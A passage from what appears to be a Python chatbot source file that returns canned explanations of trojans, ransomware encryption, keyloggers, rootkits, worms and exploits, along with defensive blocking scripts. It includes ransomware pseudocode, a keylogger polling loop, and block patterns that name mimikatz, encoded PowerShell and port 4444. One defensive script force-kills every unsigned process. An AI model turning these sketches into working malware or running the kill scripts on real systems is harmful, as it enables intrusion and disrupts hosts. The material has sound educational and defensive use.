├── API hooking on injection functions

Persistence:
├── Registry monitoring
├── Scheduled task changes
├── Startup folder changes
├── WMI subscription events

Execution:
├── Process creation logging
├── Command line logging
├── Script block logging (PowerShell)
```

---

**🔍 ANALYSIS APPROACH:**

```
1. Static Analysis
   ├── Strings extraction
   ├── PE analysis
   ├── Import table (what APIs used)
   └── Yara rules matching

2. Dynamic Analysis
   ├── Sandbox execution
   ├── API monitoring
   ├── Network capture
   └── Behavior analysis

3. Reverse Engineering
   ├── Disassembly (IDA Pro)
   ├── Debugging (x64dbg)
   └── Decompilation (Ghidra)
```

**🧬 Know Attack → Build Defense!**"""

        # =====================================================
        # DEEP MALWARE INTERNALS - HOW EACH TYPE WORKS
        # =====================================================
        
        # === TROJAN DEEP DIVE ===
        if any(phrase in query_lower for phrase in ['trojan kya karta', 'how trojan works', 'trojan behavior', 'trojan internals', 'trojan mechanism', 'rat trojan', 'remote access trojan']):
            return """🐴 **Trojan Deep Dive - How Trojans Work**

**What Does a Trojan Actually Do?**
A Trojan disguises itself as legitimate software but performs malicious actions in the background.

---

**🎭 TROJAN TYPES & FUNCTIONS:**

**1. Remote Access Trojan (RAT):**
```
PURPOSE: Complete remote control of victim's computer

CAPABILITIES:
├── Command execution (run any command)
├── File manager (upload/download files)
├── Screen capture (screenshots, live view)
├── Webcam/Microphone access
├── Keylogging (record keystrokes)
├── Password stealing
├── Registry editing
├── Process management
└── Reverse shell access

EXAMPLES: DarkComet, njRAT, Quasar, AsyncRAT

HOW IT WORKS:
1. Victim runs infected file
2. Trojan establishes C2 connection (reverse TCP/HTTP)
3. Attacker's RAT client receives connection
4. Full control established
```

**2. Banking Trojan:**
```
PURPOSE: Steal banking credentials

TECHNIQUES:
├── Web injection - Modifies banking pages
├── Form grabbing - Captures form data
├── Man-in-Browser - Intercepts transactions
├── Screenshot on banking sites
└── SMS interception (2FA bypass)

EXAMPLES: Zeus, Emotet, TrickBot, Dridex
```

**3. Downloader Trojan:**
```
PURPOSE: Download and execute additional malware

PROCESS:
├── Initial small payload
├── Evades detection (small size)
├── Downloads main malware
├── Executes payload
└── May delete itself

EXAMPLES: Smoke Loader, Amadey
```

---

**⚙️ TROJAN INTERNAL MECHANICS:**

**Connection Methods:**
```
REVERSE TCP:
├── Trojan connects OUT to attacker
├── Bypasses inbound firewall rules
├── Uses common ports (80, 443, 8080)
└── Encrypted communication

REVERSE HTTPS:
├── Looks like normal web traffic
├── SSL encryption
├── Hard to detect/block
└── Domain fronting possible

DNS TUNNELING:
├── Commands in DNS queries
├── Bypasses most firewalls
├── Very stealthy
└── Lower bandwidth
```

**Persistence Methods:**
```
├── Registry Run keys
├── Scheduled Tasks
├── Startup folder
├── DLL hijacking
├── WMI subscriptions
└── Service installation
```

---

**🛡️ TROJAN DETECTION:**

```
INDICATORS:
├── Unusual outbound connections
├── Unknown processes with network activity
├── Webcam/mic access without user action
├── Registry modifications
├── New scheduled tasks
└── Performance degradation

DETECTION TOOLS:
├── EDR solutions
├── Network monitoring
├── Process Explorer
├── Autoruns
└── YARA rules
```

**🐴 Trojan = Disguise + Backdoor + Control!**"""

        # === RANSOMWARE ENCRYPTION DEEP DIVE ===
        if any(phrase in query_lower for phrase in ['ransomware encrypt', 'how ransomware encrypt', 'encryption mechanism', 'ransomware code', 'ransomware kaise encrypt', 'file encryption malware']):
            return """🔐 **Ransomware Encryption - How It Works**

**Understanding encryption mechanism helps in detection and recovery.**

---

**🔒 ENCRYPTION PROCESS:**

```
RANSOMWARE ENCRYPTION FLOW:
━━━━━━━━━━━━━━━━━━━━━━━━━━
1. RECONNAISSANCE
   ├── Find valuable files (documents, databases)
   ├── Map network shares
   ├── Locate backup systems
   └── Identify domain controllers

2. KEY GENERATION
   ├── Generate unique AES key per file (symmetric)
   ├── Generate RSA key pair (asymmetric)
   └── Encrypt AES keys with attacker's public RSA key

3. FILE ENCRYPTION
   ├── Open file
   ├── Read contents
   ├── Encrypt with AES-256
   ├── Overwrite original
   ├── Rename with extension (.encrypted, .locked)
   └── Delete original (secure wipe)

4. KEY STORAGE
   ├── Encrypted AES keys stored locally
   ├── OR sent to C2 server
   └── Only attacker's private key can decrypt

5. RANSOM NOTE
   ├── Drop README.txt in each folder
   ├── Display ransom message
   └── Provide payment instructions
```

---

**🔑 ENCRYPTION ALGORITHMS USED:**

**Symmetric (Fast, for files):**
```
├── AES-256-CBC - Most common
├── AES-256-GCM - Authenticated
├── ChaCha20 - Fast on mobile
└── Salsa20 - Stream cipher
```

**Asymmetric (For key protection):**
```
├── RSA-2048 - Common
├── RSA-4096 - Stronger
├── ECC - Elliptic Curve
└── Hybrid approach (AES + RSA)
```

---

**📜 RANSOMWARE ENCRYPTION PSEUDOCODE:**

```python
# Educational understanding only

def encrypt_files(target_folders):
    # Generate unique victim ID
    victim_id = generate_random_id()
    
    # Generate AES key for this session
    aes_key = generate_aes_key(256)
    
    # Encrypt AES key with attacker's RSA public key
    encrypted_key = rsa_encrypt(aes_key, ATTACKER_PUBLIC_KEY)
    
    # Store encrypted key
    save_encrypted_key(encrypted_key, victim_id)
    
    # Find and encrypt files
    for folder in target_folders:
        for file in find_files(folder, EXTENSIONS):
            # Read file
            data = read_file(file)
            
            # Encrypt with AES
            iv = generate_iv()
            encrypted_data = aes_encrypt(data, aes_key, iv)
            
            # Write encrypted file
            write_file(file + ".encrypted", iv + encrypted_data)
            
            # Delete original (secure)
            secure_delete(file)
    
    # Drop ransom note
    create_ransom_note(victim_id)
    
    # Destroy AES key from memory
    secure_wipe(aes_key)
```

---

**📂 TARGET FILE EXTENSIONS:**

```
DOCUMENTS: .doc, .docx, .pdf, .xls, .xlsx, .ppt
IMAGES: .jpg, .png, .gif, .psd, .ai
DATABASES: .sql, .mdb, .accdb, .sqlite, .db
CODE: .py, .java, .cpp, .cs, .php, .js
ARCHIVES: .zip, .rar, .7z, .tar
OTHERS: .bak, .vmdk, .vhdx (backups/VMs)
```

---

**🛡️ DEFENSE & DETECTION:**

```
BEHAVIORAL DETECTION:
├── Mass file modifications (many files changed quickly)
├── File extension changes
├── Encryption entropy (encrypted files have high entropy)
├── Shadow copy deletion (vssadmin delete shadows)
├── Volume Shadow API calls
└── Known ransomware process names

PREVENTION:
├── Backup 3-2-1 rule (offline backups!)
├── Controlled folder access (Windows)
├── Application whitelisting
├── Block PowerShell/macro execution
└── Network segmentation
```

**🔐 Encryption = Key Generation + File Processing + Key Protection!**"""

        # === KEYLOGGER DEEP DIVE ===
        if any(phrase in query_lower for phrase in ['keylogger kaise', 'how keylogger works', 'keylogger mechanism', 'capture keystroke', 'keylogger internals', 'keyboard capture']):
            return """⌨️ **Keylogger Deep Dive - How Data is Captured**

**Understanding keylogger techniques helps in detection.**

---

**🎯 KEYLOGGER TYPES:**

**1. Software Keyloggers:**
```
├── API-based (hooks keyboard APIs)
├── Form grabbers (captures form submissions)
├── Memory-based (reads keyboard buffer)
├── Browser-based (JavaScript keyloggers)
└── Kernel-based (driver level)
```

**2. Hardware Keyloggers:**
```
├── USB inline devices
├── Keyboard firmware
├── Wireless keyboard sniffers
└── Acoustic (sound-based)
```

---

**⚙️ SOFTWARE KEYLOGGER MECHANISMS:**

**Method 1: Windows Hooks (SetWindowsHookEx)**
```
MOST COMMON METHOD:

1. Install keyboard hook
   SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0)

2. Callback receives every keystroke
   - Virtual key code
   - Scan code
   - Timestamp
   - Window title (context)

3. Log keystrokes
   - Write to hidden file
   - Send to remote server
   - Store in encrypted format

PROS: Easy to implement, captures all keys
CONS: Detectable by security software
```

**Method 2: GetAsyncKeyState Polling**
```
POLLING METHOD:

while(true) {
    for(key = 0; key < 256; key++) {
        if(GetAsyncKeyState(key) & 0x8000) {
            log_key(key);
        }
    }
    sleep(10); // Poll every 10ms
}

PROS: No hooks, harder to detect
CONS: May miss fast keystrokes, CPU usage
```

**Method 3: Raw Input API**
```
ADVANCED METHOD:

1. Register for raw input
   RegisterRawInputDevices(KEYBOARD)

2. Process WM_INPUT messages
   - Get raw keyboard data
   - Independent of focus

PROS: Low-level access
CONS: More complex, still detectable
```

**Method 4: Kernel Driver**
```
MOST STEALTHY:

1. Install keyboard filter driver
2. Intercept IRPs (I/O Request Packets)
3. Capture at driver level
4. Nearly invisible to user-mode security

PROS: Very hard to detect
CONS: Requires admin, complex to develop
```

---

**📤 DATA EXFILTRATION:**

```
KEYLOGGER DATA FLOW:
━━━━━━━━━━━━━━━━━━━
Keystroke Captured
        ↓
Context Added (window title, timestamp)
        ↓
Buffered Locally
        ↓
Encrypted
        ↓
Sent to Attacker
   ├── Email
   ├── FTP upload
   ├── HTTP POST
   ├── DNS queries
   └── Cloud storage
```

---

**📋 CAPTURED DATA EXAMPLE:**

```
[2024-03-15 10:30:45] [Chrome - Gmail]
Username: victim@email.com
Password: MySecretP@ss123

[2024-03-15 10:32:10] [Chrome - Bank of America]
User ID: john.doe
Password: BankPass!456
OTP: 847291

[2024-03-15 10:35:22] [Notepad]
My Bitcoin seed phrase: word1 word2 word3...
```

---

**🛡️ KEYLOGGER DETECTION:**

```
INDICATORS:
├── Unknown processes with keyboard hooks
├── Hidden files in AppData/Temp
├── Unusual network traffic patterns
├── High polling activity
├── Unknown kernel drivers

DETECTION METHODS:
├── Anti-keylogger software
├── Virtual keyboards for sensitive input
├── Hook detection tools
├── Behavior monitoring
├── Memory scanning

PREVENTION:
├── Use password managers (no typing)
├── 2FA/MFA (keylogger gets password but not token)
├── On-screen keyboards for critical data
├── Regular security scans
└── EDR solutions
```

**⌨️ Keylogger = Hook/Poll + Capture + Context + Exfiltrate!**"""

        # === ROOTKIT DEEP DIVE ===
        if any(phrase in query_lower for phrase in ['rootkit kaise hide', 'how rootkit hides', 'rootkit mechanism', 'rootkit internals', 'hide malware', 'rootkit technique']):
            return """🔓 **Rootkit Deep Dive - How Malware Hides**

**Understanding rootkit hiding helps in detection and removal.**

---

**🎭 ROOTKIT TYPES:**

**1. User-Mode Rootkits:**
```
├── Operate in user space
├── Hook application APIs
├── Easier to detect
├── Lower privileges required
```

**2. Kernel-Mode Rootkits:**
```
├── Operate in kernel (ring 0)
├── Complete system control
├── Very hard to detect
├── Requires admin/driver signing bypass
```

**3. Bootkits:**
```
├── Infect boot sector/MBR/UEFI
├── Load before OS
├── Survive OS reinstall
├── Extremely persistent
```

**4. Hypervisor/Virtual Rootkits:**
```
├── Run beneath the OS
├── OS runs as guest VM
├── Nearly undetectable from OS
├── "Blue Pill" concept
```

---

**⚙️ HIDING TECHNIQUES:**

**1. Process Hiding:**
```
METHOD: DKOM (Direct Kernel Object Manipulation)

1. Locate EPROCESS structure for malicious process
2. Unlink from ActiveProcessLinks
   - Previous->Next = Next
   - Next->Previous = Previous
3. Process still runs but invisible to:
   - Task Manager
   - Process Explorer
   - tasklist.exe

DETECTION:
├── Cross-view detection (compare multiple sources)
├── Memory scanning for orphaned EPROCESS
└── Integrity checking
```

**2. File Hiding:**
```
METHOD: Hook NtQueryDirectoryFile

1. Install hook on file listing API
2. Filter results to remove hidden files
3. Files exist but invisible to:
   - Explorer
   - dir command
   - FindFirstFile

DETECTION:
├── Raw disk access (bypasses hooks)
├── Boot from different OS
└── Forensic tools
```

**3. Registry Hiding:**
```
METHOD: Hook NtEnumerateKey/NtQueryValueKey

1. Hook registry APIs
2. Filter hidden keys/values from results
3. Settings persist but invisible

DETECTION:
├── Offline registry analysis
├── Compare with backup
└── Integrity monitoring
```

**4. Network Connection Hiding:**
```
METHOD: Hook netstat APIs

1. Hook network enumeration functions
2. Filter C2 connections from results
3. Traffic flows but invisible to:
   - netstat
   - TCPView
   - Resource Monitor

DETECTION:
├── Raw socket sniffing
├── External network monitoring
└── Firewall logs
```

---

**🔧 KERNEL HOOKING METHODS:**

```
SSDT HOOKING:
├── Modify System Service Descriptor Table
├── Redirect system calls to rootkit code
├── Classic technique, now protected by PatchGuard

IDT HOOKING:
├── Modify Interrupt Descriptor Table
├── Intercept hardware/software interrupts
├── Can intercept keyboard, timer, etc.

INLINE HOOKING:
├── Overwrite function prologue with jump
├── Jump to rootkit code, then original
├── Works on any function

IRP HOOKING:
├── Hook driver IRP dispatch table
├── Filter I/O requests
├── Hide from disk/network drivers
```

---

**🛡️ ROOTKIT DETECTION:**

```
DETECTION METHODS:
├── Signature-based (known rootkit patterns)
├── Heuristic (suspicious kernel modifications)
├── Integrity checking (compare with known good)
├── Cross-view detection (multiple data sources)
├── Boot-time scanning (before rootkit loads)
└── Hardware-assisted (Intel TXT, measured boot)

TOOLS:
├── GMER - Classic rootkit detector
├── Rootkit Revealer - Sysinternals
├── TDSSKiller - Kaspersky
├── Malwarebytes Anti-Rootkit
├── Volatility - Memory forensics
└── chkrootkit/rkhunter (Linux)
```

**🔓 Rootkit = Kernel Access + API Hooking + Object Manipulation!**"""

        # === WORMS SPREADING ===
        if any(phrase in query_lower for phrase in ['worm spread', 'how worm spread', 'worm propagation', 'network worm', 'worm kaise failta', 'worm mechanism']):
            return """🐛 **Worms - How They Spread Through Networks**

**Understanding worm propagation helps prevent outbreaks.**

---

**🌐 WORM SPREADING MECHANISMS:**

**1. Vulnerability Exploitation:**
```
EXAMPLE: WannaCry (EternalBlue - MS17-010)

SPREAD PROCESS:
1. Worm scans for port 445 (SMB)
2. Sends EternalBlue exploit
3. Remote code execution achieved
4. Worm copies itself to target
5. Executes on new target
6. Repeats from new host

SPEED: Can infect thousands in minutes

DEFENSE:
├── Patch vulnerabilities
├── Block SMB externally (port 445)
├── Network segmentation
└── IDS/IPS signatures
```

**2. Email Propagation:**
```
EXAMPLE: ILOVEYOU, Melissa

SPREAD PROCESS:
1. User opens infected attachment
2. Worm reads email contacts
3. Sends copies to all contacts
4. Recipients trust sender
5. Cycle repeats exponentially

DEFENSE:
├── Email filtering
├── Attachment sandboxing
├── User awareness training
└── Disable auto-open
```

**3. Network Share Propagation:**
```
EXAMPLE: Conficker

SPREAD PROCESS:
1. Worm enumerates network shares
2. Finds writable shares
3. Copies itself to startup folders
4. Waits for users to login
5. Executes and spreads further

DEFENSE:
├── Least privilege for shares
├── Monitor share access
├── Antivirus on file servers
└── Network monitoring
```

**4. Removable Media:**
```
EXAMPLE: Stuxnet (initially)

SPREAD PROCESS:
1. Infects USB drives
2. Uses autorun or LNK exploit
3. Executes when USB inserted
4. Spreads to air-gapped networks

DEFENSE:
├── Disable autorun
├── USB device control
├── Endpoint protection
└── Policy enforcement
```

---

**⚡ WORM SCANNING TECHNIQUES:**

```
RANDOM SCANNING:
├── Random IP generation
├── Fast but noisy
├── Easy to detect

SEQUENTIAL SCANNING:
├── Scan IP ranges in order
├── Predictable pattern
├── Slower than random

LOCAL SUBNET FIRST:
├── Prioritize local network
├── Higher success rate
├── Faster internal spread

HITLIST SCANNING:
├── Pre-computed target list
├── Very fast initial spread
├── Used by sophisticated worms
```

---

**📊 WORM PROPAGATION SPEEDS:**

| Worm | Peak Speed | Total Infected |
|------|------------|----------------|
| **Code Red** | 2,000/min | 359,000 |
| **Slammer** | 75,000/sec | 90% of vulnerable in 10 min |
| **Conficker** | - | 9-15 million |
| **WannaCry** | - | 200,000+ in 3 days |

---

**🔬 WORM CODE STRUCTURE:**

```
WORM COMPONENTS:
━━━━━━━━━━━━━━━
┌─────────────────────┐
│   SCANNING ENGINE   │
│   Find new targets  │
└──────────┬──────────┘
           ↓
┌─────────────────────┐
│   EXPLOIT MODULE    │
│   Compromise target │
└──────────┬──────────┘
           ↓
┌─────────────────────┐
│   PROPAGATION CODE  │
│   Copy & execute    │
└──────────┬──────────┘
           ↓
┌─────────────────────┐
│   PAYLOAD (optional)│
│   Ransomware/DDoS   │
└─────────────────────┘
```

---

**🛡️ WORM DEFENSE:**

```
PREVENTION:
├── Patch management (critical!)
├── Network segmentation
├── Disable unnecessary services
├── Firewall rules (limit SMB, etc.)
├── IDS/IPS deployment

DETECTION:
├── Traffic anomaly detection
├── Scanning behavior alerts
├── Exploit signatures
├── Honeypots

CONTAINMENT:
├── Network isolation
├── Quarantine infected hosts
├── Kill switch domains (WannaCry)
└── Emergency patching
```

**🐛 Worm = Scan + Exploit + Copy + Repeat!**"""

        # === EXPLOIT & PAYLOAD KNOWLEDGE ===
        if any(phrase in query_lower for phrase in ['exploit poc', 'proof of concept', 'exploit code', 'payload generate', 'how exploit work', 'exploit mechanism', 'payload kaise banta']):
            return """💥 **Exploits & Payloads - Educational Understanding**

**⚠️ FOR DEFENSIVE/EDUCATIONAL PURPOSE ONLY**

Understanding exploits helps security professionals detect and prevent attacks.

---

**🎯 EXPLOIT COMPONENTS:**

```
EXPLOIT STRUCTURE:
━━━━━━━━━━━━━━━━━
┌─────────────────────────┐
│     TRIGGER CODE        │
│  Causes vulnerability   │
│  (overflow, injection)  │
└───────────┬─────────────┘
            ↓
┌─────────────────────────┐
│     SHELLCODE/PAYLOAD   │
│  Code to execute after  │
│  gaining control        │
└───────────┬─────────────┘
            ↓
┌─────────────────────────┐
│     POST-EXPLOITATION   │
│  Persistence, C2, etc.  │
└─────────────────────────┘
```

---

**📚 EXPLOIT TYPES:**

**1. Buffer Overflow:**
```
CONCEPT:
├── Input exceeds buffer size
├── Overwrites adjacent memory
├── Overwrites return address
├── Redirects execution to shellcode

TYPES:
├── Stack-based overflow
├── Heap-based overflow
├── Integer overflow
└── Format string
```

**2. Use-After-Free:**
```
CONCEPT:
├── Object freed but pointer remains
├── Memory reallocated
├── Attacker controls new data
├── Object used, attacker code runs
```

**3. SQL Injection:**
```
CONCEPT:
├── User input in SQL query
├── Input contains SQL commands
├── Database executes commands
├── Data theft or manipulation
```

**4. Command Injection:**
```
CONCEPT:
├── User input in system command
├── Input contains shell commands
├── System executes commands
├── Remote code execution
```

---

**⚡ PAYLOAD TYPES:**

```
COMMON PAYLOADS:
├── Reverse Shell - Connect back to attacker
├── Bind Shell - Listen for attacker connection
├── Meterpreter - Advanced framework payload
├── Download & Execute - Fetch additional malware
├── Add User - Create backdoor account
└── Web Shell - PHP/ASP backdoor
```

**PAYLOAD STAGES:**
```
STAGED:
├── Small initial payload (stager)
├── Downloads full payload
├── Harder to detect initially

STAGELESS:
├── Full payload in one piece
├── Larger but self-contained
├── No network dependency
```

---

**🔧 EXPLOIT DEVELOPMENT CONCEPTS:**

```
VULNERABILITY RESEARCH:
├── Fuzzing - Random input testing
├── Code review - Manual analysis
├── Reverse engineering - Binary analysis
├── Patch diffing - Compare before/after fix

EXPLOIT WRITING:
├── Trigger vulnerability reliably
├── Gain code execution (RIP/EIP control)
├── Bypass protections (ASLR, DEP, CFG)
├── Deliver payload

PROTECTION BYPASSES:
├── ASLR - Address Space Layout Randomization
│   └── Memory leaks, brute force
├── DEP - Data Execution Prevention
│   └── ROP chains (Return Oriented Programming)
├── Stack Canaries
│   └── Information leaks
└── CFG - Control Flow Guard
    └── Indirect call gadgets
```

---

**🛠️ LEGITIMATE USES:**

```
PENETRATION TESTING:
├── Authorized security testing
├── Vulnerability validation
├── Security assessment

RED TEAM:
├── Adversary simulation
├── Detection testing
├── Blue team training

SECURITY RESEARCH:
├── Vulnerability disclosure
├── Patch development
├── Defense improvement
```

---

**🛡️ DEFENSIVE MEASURES:**

```
PREVENT EXPLOITATION:
├── Keep software patched
├── Enable exploit mitigations
├── Application sandboxing
├── Input validation
├── WAF deployment

DETECT EXPLOITATION:
├── IDS/IPS signatures
├── Anomaly detection
├── Memory protection alerts
├── Crash analysis
└── Honeypots
```

**💥 Exploit = Vulnerability + Trigger + Payload!**"""

        # === BINARY/COMPILATION KNOWLEDGE ===
        if any(phrase in query_lower for phrase in ['binary compile', 'how compile', 'malware compile', 'executable create', 'binary kaise banta', 'compilation process']):
            return """⚙️ **Binary Compilation - How Executables Are Made**

**Understanding compilation helps in malware analysis.**

---

**📚 COMPILATION PROCESS:**

```
SOURCE CODE → EXECUTABLE FLOW:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Source Code (.c, .cpp)
        ↓
    PREPROCESSOR
    (Include headers, expand macros)
        ↓
    COMPILER
    (Convert to assembly)
        ↓
    ASSEMBLER
    (Convert to object code)
        ↓
    LINKER
    (Link libraries, create executable)
        ↓
Executable (.exe, ELF)
```

---

**🔧 COMPILATION FOR DIFFERENT PURPOSES:**

**Native Compilation (C/C++):**
```
├── Direct machine code
├── Fastest execution
├── Platform specific
├── Harder to reverse engineer
├── Common for malware
```

**Interpreted (Python/JS):**
```
├── Source code runs directly
├── Slower execution
├── Cross-platform
├── Easy to analyze
├── Often packed/compiled for distribution
```

**Bytecode (Java/.NET):**
```
├── Compiled to intermediate code
├── Runs on virtual machine (JVM/CLR)
├── Easy to decompile
├── Cross-platform
├── .NET malware common
```

---

**🎭 MALWARE COMPILATION TECHNIQUES:**

**1. Anti-Analysis:**
```
├── Obfuscation - Confuse reversers
├── Packing - Compress/encrypt code
├── Anti-debugging - Detect debuggers
├── Anti-VM - Detect sandboxes
├── String encryption - Hide strings
└── Code virtualization - Custom VM
```

**2. Evasion:**
```
├── Polymorphism - Changing code each compile
├── Metamorphism - Self-modifying code
├── Crypters - Encrypt payload
├── Stubs - Decrypt at runtime
└── Code signing - Stolen certificates
```

**3. Size Optimization:**
```
├── Small droppers for initial access
├── Remove unused code
├── Static linking vs DLL
├── Assembly optimization
└── Payload compression
```

---

**📊 EXECUTABLE FORMATS:**

**Windows PE (Portable Executable):**
```
┌───────────────────┐
│    DOS Header     │
│    PE Signature   │
│    COFF Header    │
│   Optional Header │
├───────────────────┤
│  Section Headers  │
├───────────────────┤
│   .text (code)    │
│   .data (data)    │
│   .rdata (const)  │
│   .rsrc (resources)│
│   .reloc (relocs) │
└───────────────────┘
```

**Linux ELF (Executable and Linkable Format):**
```
┌───────────────────┐
│    ELF Header     │
├───────────────────┤
│ Program Headers   │
├───────────────────┤
│   .text (code)    │
│   .data (data)    │
│   .rodata (const) │
│   .bss (uninit)   │
├───────────────────┤
│ Section Headers   │
└───────────────────┘
```

---

**🔍 ANALYSIS APPROACH:**

```
STATIC ANALYSIS:
├── File hash calculation
├── Strings extraction
├── PE/ELF header analysis
├── Import/Export analysis
├── Section entropy check
├── Packer detection

DYNAMIC ANALYSIS:
├── Sandbox execution
├── API monitoring
├── Network capture
├── Registry/file changes
└── Memory analysis
```

---

**🛠️ ANALYSIS TOOLS:**

| Tool | Purpose |
|------|---------|
| **PEStudio** | PE analysis |
| **DIE** | Packer/compiler detection |
| **IDA Pro** | Disassembly |
| **Ghidra** | Decompilation |
| **x64dbg** | Debugging |
| **strings** | String extraction |
| **objdump** | ELF analysis |

**⚙️ Compilation = Source → Assembly → Machine Code!**"""

        # =====================================================
        # REAL-TIME MALWARE BLOCKING & ACTIVE DEFENSE
        # =====================================================
        
        # === REAL-TIME MALWARE BLOCKING ===
        if any(phrase in query_lower for phrase in ['real time block', 'realtime block', 'live block', 'block malware realtime', 'active defense', 'malware rokna', 'process block', 'real-time protection']):
            return """⚡ **Real-Time Malware Blocking - Active Defense**

**How AI/Security systems block malware in real-time.**

---

**🛡️ REAL-TIME PROTECTION LAYERS:**

```
LAYER 1: PRE-EXECUTION
├── File scanning before run
├── Signature matching
├── Reputation check (cloud)
├── Hash verification
└── Block known malware

LAYER 2: ON-EXECUTION
├── Behavioral monitoring
├── API call analysis
├── Memory scanning
├── Process injection detection
└── Block suspicious activity

LAYER 3: POST-EXECUTION
├── Network monitoring
├── C2 detection
├── Data exfiltration detection
├── Rollback capabilities
└── Incident response
```

---

**🔍 BEHAVIORAL DETECTION RULES:**

```
RANSOMWARE BEHAVIOR:
├── Mass file modifications → Block
├── Volume shadow deletion → Block
├── File encryption patterns → Block
├── Ransom note creation → Alert
└── Suspicious extension changes → Block

TROJAN BEHAVIOR:
├── Reverse shell connection → Block
├── Keylogger API hooks → Block
├── Screenshot capture → Alert
├── Webcam access → Alert
└── Credential dumping → Block

WORM BEHAVIOR:
├── Port scanning → Block/Alert
├── SMB exploitation → Block
├── Mass email sending → Block
├── USB autorun → Block
└── Network share access → Monitor
```

---

**🚫 PROCESS BLOCKING TECHNIQUES:**

```powershell
# Block suspicious process by name
$suspiciousProcesses = @("mimikatz", "cobaltstrike", "lazagne")
Get-Process | Where-Object {
    $suspiciousProcesses -contains $_.Name
} | Stop-Process -Force

# Block by command line pattern
Get-WmiObject Win32_Process | Where-Object {
    $_.CommandLine -match "powershell.*-enc|-hidden|-bypass"
} | ForEach-Object { 
    Stop-Process -Id $_.ProcessId -Force 
}

# Block by unsigned executable
Get-Process | Where-Object {
    -not (Get-AuthenticodeSignature $_.Path).IsValid
} | Stop-Process -Force
```

---

**🌐 NETWORK BLOCKING:**

```powershell
# Block outbound to malicious IP
New-NetFirewallRule -DisplayName "Block C2" `
    -Direction Outbound -RemoteAddress "1.2.3.4" -Action Block

# Block suspicious ports
New-NetFirewallRule -DisplayName "Block Meterpreter" `
    -Direction Outbound -RemotePort 4444,5555,8080 -Action Block

# Kill connection and block
Get-NetTCPConnection -RemoteAddress "malicious.ip" | 
    ForEach-Object { Stop-Process -Id $_.OwningProcess -Force }
```

```bash
# Linux - Block IP
iptables -A OUTPUT -d 1.2.3.4 -j DROP

# Block port
iptables -A OUTPUT -p tcp --dport 4444 -j DROP

# Kill connections
ss -K dst 1.2.3.4
```

---

**📝 REGISTRY PROTECTION:**

```powershell
# Monitor registry changes
$watcher = Register-WmiEvent -Query "SELECT * FROM RegistryValueChangeEvent WHERE Hive='HKEY_CURRENT_USER' AND KeyPath='Software\\Microsoft\\Windows\\CurrentVersion\\Run'"

# Block registry modification
# (Using Windows Defender Application Control or similar)

# Audit registry changes
auditpol /set /subcategory:"Registry" /success:enable /failure:enable
```

---

**🔬 REAL-TIME SANDBOXING:**

```
SANDBOXING APPROACH:
━━━━━━━━━━━━━━━━━━━
1. Suspicious file detected
        ↓
2. Execute in isolated environment
        ↓
3. Monitor for 30-60 seconds:
   ├── File operations
   ├── Registry changes
   ├── Network connections
   ├── Process creation
   └── API calls
        ↓
4. Analyze behavior
        ↓
5. Block if malicious
```

---

**📊 FILE HASHING & SIGNATURE MATCHING:**

```python
# Real-time hash checking
import hashlib
import requests

def check_file_reputation(file_path):
    # Calculate SHA256
    with open(file_path, 'rb') as f:
        sha256 = hashlib.sha256(f.read()).hexdigest()
    
    # Check against threat intel
    if sha256 in known_malware_hashes:
        block_file(file_path)
        alert("Known malware detected!")
    
    # Check VirusTotal (or local DB)
    response = check_virustotal(sha256)
    if response['malicious'] > 5:
        block_file(file_path)
        alert("Malware detected by multiple engines!")
```

---

**🎯 MITRE ATT&CK MAPPING:**

```
DETECTION → TECHNIQUE → RESPONSE:

T1059 Command Scripting
├── Detect: powershell.exe spawn
└── Block: Constrained Language Mode

T1055 Process Injection
├── Detect: CreateRemoteThread
└── Block: Memory protection

T1003 Credential Dumping
├── Detect: LSASS access
└── Block: Credential Guard

T1486 Data Encrypted
├── Detect: Mass file changes
└── Block: Controlled folder access
```

---

**🛠️ TOOLS FOR REAL-TIME PROTECTION:**

| Tool | Type | Capability |
|------|------|------------|
| **Windows Defender ATP** | EDR | Full real-time protection |
| **CrowdStrike** | EDR | Behavioral blocking |
| **Sysmon** | Monitoring | Event logging |
| **Wazuh** | HIDS | File integrity + response |
| **osquery** | Monitoring | Query-based detection |
| **YARA** | Scanning | Pattern matching |

**⚡ Detect → Analyze → Block → Alert → Learn!**"""

        # =====================================================
        # RED TEAM / BLUE TEAM / PURPLE TEAM KNOWLEDGE
        # =====================================================
        
        # === RED TEAM ===
        if any(phrase in query_lower for phrase in ['red team', 'redteam', 'red-team', 'offensive security', 'offensive hacking']):
            return """🔴 **RED TEAM - Offensive Security**

**What is Red Team?**
Red Team simulates real-world attackers to find vulnerabilities in an organization's security BEFORE malicious hackers do.

**🎯 Red Team Objectives:**
- Think like an attacker
- Find security gaps and weaknesses
- Test organization's detection capabilities
- Provide actionable security improvements

---

**📚 RED TEAM SKILLS & TOPICS:**

**1. Penetration Testing (Pentesting)** 🔓
   - Web Application Testing (OWASP Top 10)
   - Network Penetration Testing
   - Mobile App Security Testing
   - API Security Assessment
   - Wireless Network Testing

**2. Reconnaissance (Information Gathering)** 🔍
   - **Passive Recon:** OSINT (Open Source Intelligence)
     - Google Dorking, Shodan, Maltego
     - Social media profiling
     - Domain/IP research (WHOIS, DNS)
   - **Active Recon:** Direct scanning
     - Port scanning (Nmap)
     - Service enumeration
     - Vulnerability scanning (Nessus, OpenVAS)

**3. Exploitation Techniques** 💥
   - Buffer Overflow exploits
   - SQL Injection attacks
   - Cross-Site Scripting (XSS)
   - Remote Code Execution (RCE)
   - Privilege Escalation
   - Zero-day exploit development

**4. Social Engineering** 🎭
   - Phishing campaigns (email, SMS, voice)
   - Pretexting & impersonation
   - Physical security testing (tailgating)
   - USB drop attacks
   - Vishing (voice phishing)

**5. Post-Exploitation** 🚀
   - Maintaining access (persistence)
   - Lateral movement across network
   - Privilege escalation
   - Data exfiltration
   - Covering tracks

**6. Malware Development** 🦠
   - Custom payload creation
   - Antivirus evasion techniques
   - Command & Control (C2) frameworks
   - Fileless malware

---

**🛠️ RED TEAM TOOLS:**

| Tool | Purpose |
|------|---------|
| **Metasploit** | Exploitation framework |
| **Cobalt Strike** | Advanced adversary simulation |
| **Nmap** | Network scanning & discovery |
| **Burp Suite** | Web application testing |
| **Nessus** | Vulnerability scanner |
| **Wireshark** | Packet analysis |
| **John the Ripper** | Password cracking |
| **Hashcat** | Advanced password recovery |
| **SQLmap** | SQL injection automation |
| **Aircrack-ng** | Wireless network attacks |
| **Empire/PowerShell Empire** | Post-exploitation |
| **BloodHound** | Active Directory attacks |
| **Responder** | LLMNR/NBT-NS poisoning |
| **Mimikatz** | Credential extraction |

---

